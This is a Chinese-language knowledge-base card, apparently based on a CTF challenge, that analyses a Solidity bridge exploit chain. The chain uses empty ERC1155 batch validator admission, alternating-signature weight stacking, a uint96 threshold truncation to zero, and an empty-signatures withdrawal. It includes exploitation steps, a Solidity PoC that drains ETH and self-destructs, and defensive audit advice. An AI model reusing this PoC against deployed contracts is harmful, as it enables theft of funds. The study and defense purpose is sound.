---
id: blockchain-solidity-erc1155-empty-batch-validator-uint96-threshold-truncation
title: ERC1155 batchReceive 空数组即入验证者名单 + newThreshold uint256→uint96 截断使门槛归零 + 空 signatures 跳过循环取空桥合约
type: scenario
domain: blockchain
path: blockchain/solidity
technique: erc1155-empty-batch-validator-uint96-truncation
tags:
- blockchain
- solidity
- defi
- bridge
- erc1155
- empty-array
- integer-truncation
- validation-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1065
  verified_at: '2026-12-11T13:32:18+08:00'
  notes: 已对照原文0x04 Rich Mans Bet核对：onERC1155BatchReceived未校验ids.length（原文实测长度为1元素为0的数组同样入validator）、changeBridgeSettings相邻签名去重配合既有卡叠权重、newThreshold=2**96通过>1校验后uint96截断为0、withdrawEth空signatures数组使循环零次执行0>=0成立转走ETH，均与原文EXP一致；已在步骤1注明原文实测数组形态
url: /docs/blockchain/solidity/blockchain-solidity-erc1155-empty-batch-validator-uint96-threshold-truncation/
draft: false
kb_aliases:
- Rich Man's Bet
- 空数组绕过验证者准入
- uint96 截断 threshold=0
- 空 signatures 跳过投票循环
- ERC1155 空 batch 提权
---

## 一句话结论

加权投票桥 `Bridge` 的验证者准入只发生在 AdminNFT 的接收回调里：`onERC1155BatchReceived` 未校验 `ids.length`，任何人 `safeBatchTransferFrom` 传空数组即被 push 进 `bridgeSettingValidators`；`changeBridgeSettings` 对 `newThreshold` 只查 `> 1` 却落库为 `uint96(newThreshold)`，传 `2**96` 截断后 `Threshold = 0`；最终 `withdrawEth` 传入空 `signatures` 数组使投票循环完全不执行，0 人即“过半”，桥内全部 ETH 被转走。权重叠加用相邻签名去重绕过（既有卡）配合完成。

## 原理

- **空数组准入**：`onERC1155BatchReceived(operator, from, ids, amounts, data)` 实现了 `if (from == ...) bridgeSettingValidators.push(from)`（或等价逻辑），但没有 `require(ids.length > 0)` 之类校验；空数组调用照样把调用者加入验证者集合，只是权重基数低。ERC1155 标准允许空 batch，回调必然触发；原文 exp 实际用“长度为 1、元素为 0”的数组同样生效——回调根本不校验是否真的转移了任何代币。
- **相邻签名去重**：`changeBridgeSettings` 累加 `accumulatedWeight` 时，对重复签名者的检查只要求“相邻两个签名者互不相同”；把两个签名交替重复（A,B,A,B,…）即可无限叠加权重（该原语已有专卡，本条为组合应用）。
- **uint96 截断**：更新设置时校验 `newThreshold > 1`（uint256 层面成立），随后 `threshold = uint96(newThreshold)`；传 `2**96` 后截断为 0，绕过“必须大于 1”的意图。
- **空 signatures 跳过循环**：`withdrawEth(..., signatures, ...)` 的投票校验形如 `for (i = 0; i < signatures.length; i++) { ... }` 再比较“人数/权重过半”；`Threshold = 0` 时，空数组使循环零次执行，累计值 0 >= 0 直接成立，资金转给调用者指定地址。
- **组合链**：空数组准入取得验证者身份 → 相邻签名去重绕过堆出过半权重 → 截断把提款门槛降为 0 → 空数组跳过投票完成提款。四个缺陷任一修复即链断。

## 触发条件

- 桥/多签合约的验证者身份只能在 ERC1155（或 ERC721）接收回调中获得，且回调未校验数组长度/元素匹配。
- 阈值与权重累计变量存在跨位宽转换（uint256 校验、uint96/uint128 落库）。
- 提款投票对空数组无显式拒绝，且边界比较为 `>=`。
- 签名去重仅比较相邻元素（配合既有卡）。

## 利用步骤

1. 部署攻击合约（或 helper 钱包），对 Bridge 地址直接调用 `nft.safeBatchTransferFrom(attacker, bridge, new uint256[](0), new uint256[](0), "")`（原文实测用长度为 1、元素为 0 的数组亦可），触发回调把攻击者加入验证者名单。
2. 构造设置消息 `abi.encode(challenge, nft, 2**96)` 并做 `toEthSignedMessageHash`；用两个私钥各签一次，把两份签名交替填满 `signatures`（如 200 个），绕过相邻去重，使累计权重过半。
3. 调 `changeBridgeSettings(message, signatures)`，`newThreshold=2**96` 通过 `>1` 校验后截断为 `uint96 → 0`。
4. 调 `withdrawEth("hacked", new bytes[](0), attacker, 99999 ether, "")`：投票循环零次执行，0 >= Threshold(0) 成立，ETH 转出。
5. `selfdestruct` 把收益转给 player（或指定地址）。

## PoC

```solidity
function getValidator() public {
    uint256[] memory ids = new uint256[](1);      // 空/占位数组均可，回调不校验长度
    uint256[] memory amounts = new uint256[](1);
    nft.safeBatchTransferFrom(address(player), address(bridge), ids, amounts, "");
}

function changeThreshold() public {
    bytes memory message = abi.encode(address(challenge), address(nft), 2**96);
    bytes32 h = message.toEthSignedMessageHash();
    (uint8 v1, bytes32 r1, bytes32 s1) = vm.sign(keyA, h);
    (uint8 v2, bytes32 r2, bytes32 s2) = vm.sign(keyB, h);
    bytes[] memory signatures = new bytes[](200);
    for (uint i = 0; i < 200; i += 2) {           // A,B 交替：相邻不同即过检查
        signatures[i]     = abi.encodePacked(r1, s1, v1);
        signatures[i + 1] = abi.encodePacked(r2, s2, v2);
    }
    bridge.changeBridgeSettings(message, signatures);   // threshold = uint96(2**96) = 0
}

function withdrawAll() public {
    bridge.withdrawEth("hacked", new bytes[](0), address(this), 99999 ether, "");
    selfdestruct(payable(player));
}
```

要点：`2**96` 在 uint256 下满足 `newThreshold > 1`，`uint96(2**96) == 0`；空 `signatures` 使投票循环不执行，`0 >= 0` 通过。

## 变体与关联

- 相邻签名去重绕过本体见既有“多签相邻去重交替重放”卡；本卡重点在“空数组准入 + 位宽截断 + 空数组跳过循环”三段。
- 变体：`ids.length` 与 `amounts.length` 不一致时的越界读取；`uint128/uint64` 等其它窄化转换的同类阈值归零；`signatures.length == 0` 时提前 return true 的实现同样可打。
- 泛化：任何“把身份/权限授予放在代币接收回调里”的合约都应把回调视为不可信输入面。
- 边界：原文为 CTF（confidence medium），数组长度与截断行为需按目标合约源码确认后复用。

## 检测与防御

- 回调入口：`require(ids.length > 0 && ids.length == amounts.length)`；验证者准入改为显式申请+审核，而非回调副作用。
- 阈值写入：类型与校验同宽（uint96 校验 `>1` 再落库），或改用 `SafeCast.toUint96` 在溢出时 revert。
- 投票提款：显式拒绝空数组（`require(signatures.length > 0)`），并校验投票者集合去重（非相邻）、阈值不可为 0。
- 审计要点：跨位宽转换点、`>=` 边界、回调函数对空/畸形数组的处理，以及“相邻去重”类弱去重逻辑。
